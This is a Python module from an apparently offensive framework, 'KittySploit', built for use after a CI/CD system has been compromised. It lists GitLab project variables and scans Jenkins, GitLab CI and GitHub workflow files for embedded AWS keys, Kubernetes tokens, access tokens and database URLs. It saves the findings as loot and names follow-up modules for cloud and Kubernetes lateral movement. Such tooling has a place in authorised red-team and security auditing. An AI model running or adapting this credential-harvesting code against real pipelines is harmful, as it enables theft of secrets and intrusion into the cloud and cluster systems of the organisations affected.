#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Enumerate secrets in CI/CD pipelines via an authenticated cicd session.

After compromising Jenkins/GitLab/GitHub (token, admin, or SSRF to internal CI),
run this module to list project variables, exposed Jenkinsfiles, and patterns
that often lead to cloud or Kubernetes lateral movement.
"""

from __future__ import annotations

import json

from kittysploit import *
from lib.protocols.cicd.cicd_session_mixin import CicdSecretsMixin
from lib.protocols.cicd.client import GitlabApiClient, GithubApiClient
from lib.protocols.cicd.secrets import GitlabCiSecretsScanner, JenkinsCiScanner


class Module(Post, CicdSecretsMixin):
    __info__ = {
        "name": "CI/CD Pipeline Secret Scan",
        "description": (
            "Gather pipeline variables and scan CI configs for embedded secrets "
            "(AWS keys, kube tokens, glpat/ghp, DB URLs) using a cicd API session."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.CICD,
        "tags": ["cicd", "devsecops", "secrets", "jenkins", "gitlab", "github"],
        "agent": {
            "risk": "intrusive",
            "effects": ["active_exploitation", "credential_access"],
            "expected_requests": 12,
            "reversible": True,
            "approval_required": True,
            "produces": ["credentials", "risk_signals"],
            "chain": {
                "consumes_capabilities": ["cicd_token"],
                "produces_capabilities": ["cloud_credentials", "kube_credentials"],
                "suggested_followups": [
                    "post/cicd/gather/credential_store",
                    "post/cicd/gather/runner_tokens",
                    "post/cicd/gather/container_registry_creds",
                    "post/cicd/manage/spawn_aws_session",
                    "post/aws/gather/enum_iam",
                    "post/kubernetes/manage/spawn_session_from_loot",
                    "post/kubernetes/analyze/token_privesc",
                    "post/kubernetes/gather/secrets",
                ],
            },
        },
    }

    max_projects = OptInteger(25, "Max GitLab/GitHub projects to inspect", False)
    export_json = OptString("", "Optional output JSON path under loot/", False)
    include_variable_values = OptBool(
        False,
        "Print GitLab masked variable values when API returns them (noisy)",
        False,
    )

    def check(self):
        client = self.open_cicd()
        probe = client.ping()
        if not probe.get("ok"):
            print_error("CI/CD session is not reachable")
            return False
        return True

    def run(self):
        client = self.open_cicd()
        platform = self.cicd_platform
        findings = []
        print_info("=" * 80)
        print_status(f"CI/CD secret scan — platform={platform}")

        jenkins = JenkinsCiScanner()
        gitlab_probe = GitlabCiSecretsScanner()

        if platform == "jenkins":
            findings.extend(jenkins.scan(client.http_request))
        elif platform == "gitlab":
            findings.extend(gitlab_probe.scan(client.http_request))
            api = client if isinstance(client, GitlabApiClient) else client
            list_projects = getattr(api, "list_projects", getattr(api, "list_gitlab_projects", None))
            project_variables = getattr(
                api, "project_variables", getattr(api, "gitlab_project_variables", None)
            )
            repo_file = getattr(api, "repository_file", getattr(api, "gitlab_file", None))
            if not list_projects:
                print_error("GitLab client missing list_projects")
                return False
            for project in list_projects(int(self.max_projects or 25)):
                pid = project.get("id")
                name = project.get("path_with_namespace") or project.get("name")
                if not pid:
                    continue
                variables = project_variables(int(pid))
                for var in variables:
                    key = var.get("key") or ""
                    masked = var.get("masked")
                    finding = {
                        "kind": "gitlab_ci_variable",
                        "project": name,
                        "key": key,
                        "masked": masked,
                        "protected": var.get("protected"),
                        "severity": "high" if key.upper().endswith(("_KEY", "_TOKEN", "_PASSWORD")) else "medium",
                    }
                    if self.include_variable_values and var.get("value"):
                        val = str(var.get("value"))
                        finding["value_masked"] = val[:3] + "…" + val[-3:] if len(val) > 8 else "…"
                    findings.append(finding)
                for ci_path in (".gitlab-ci.yml", "gitlab-ci.yml"):
                    body = repo_file(int(pid), ci_path)
                    if body:
                        secrets = gitlab_probe.extract_ci_secrets(body)
                        findings.append(
                            {
                                "kind": "gitlab_ci_in_repo",
                                "project": name,
                                "path": ci_path,
                                "secrets": secrets[:25],
                                "severity": "critical" if secrets else "info",
                            }
                        )
        elif platform == "github":
            api = client if isinstance(client, GithubApiClient) else client
            list_repos = getattr(api, "list_repos", getattr(api, "github_repos", None))
            workflow_files = getattr(api, "workflow_files", getattr(api, "github_workflow_files", None))
            file_contents = getattr(api, "file_contents", getattr(api, "github_file_raw", None))
            if not list_repos:
                print_error("GitHub client missing list_repos")
                return False
            for repo in list_repos(int(self.max_projects or 25)):
                full = str(repo.get("full_name") or "")
                if "/" not in full:
                    continue
                owner, rname = full.split("/", 1)
                for wf_path in workflow_files(owner, rname):
                    body = file_contents(owner, rname, wf_path)
                    if not body:
                        continue
                    secrets = gitlab_probe.extract_ci_secrets(body)
                    if secrets:
                        findings.append(
                            {
                                "kind": "github_workflow",
                                "repo": full,
                                "path": wf_path,
                                "secrets": secrets[:25],
                                "severity": "critical"
                                if any(s.get("severity") == "critical" for s in secrets)
                                else "medium",
                            }
                        )
        else:
            print_warning(f"Unsupported platform: {platform}")
            return False

        if not findings:
            print_warning("No CI/CD secret hints found")
            return self.module_result(success=True, data={"findings": []})

        critical = [f for f in findings if f.get("severity") in ("critical", "high")]
        for item in findings[:30]:
            kind = item.get("kind", "?")
            label = item.get("project") or item.get("repo") or item.get("path") or ""
            print_info(f"  [{item.get('severity', 'info')}] {kind} {label}")
            if item.get("secrets"):
                for s in item["secrets"][:5]:
                    print_info(f"      secret: {s.get('kind') or s.get('category')} — {s.get('name', '')}")

        print_success(f"{len(findings)} finding(s) ({len(critical)} high/critical)")

        if self.export_json:
            relpath = str(self.export_json).lstrip("/")
            payload = {"platform": platform, "findings": findings}
            if self.write_out_dir(relpath, json.dumps(payload, indent=2), quiet=True):
                print_success(f"Exported to {self.output_dir_path(relpath)}")

        return self.module_result(success=True, data={"findings": findings})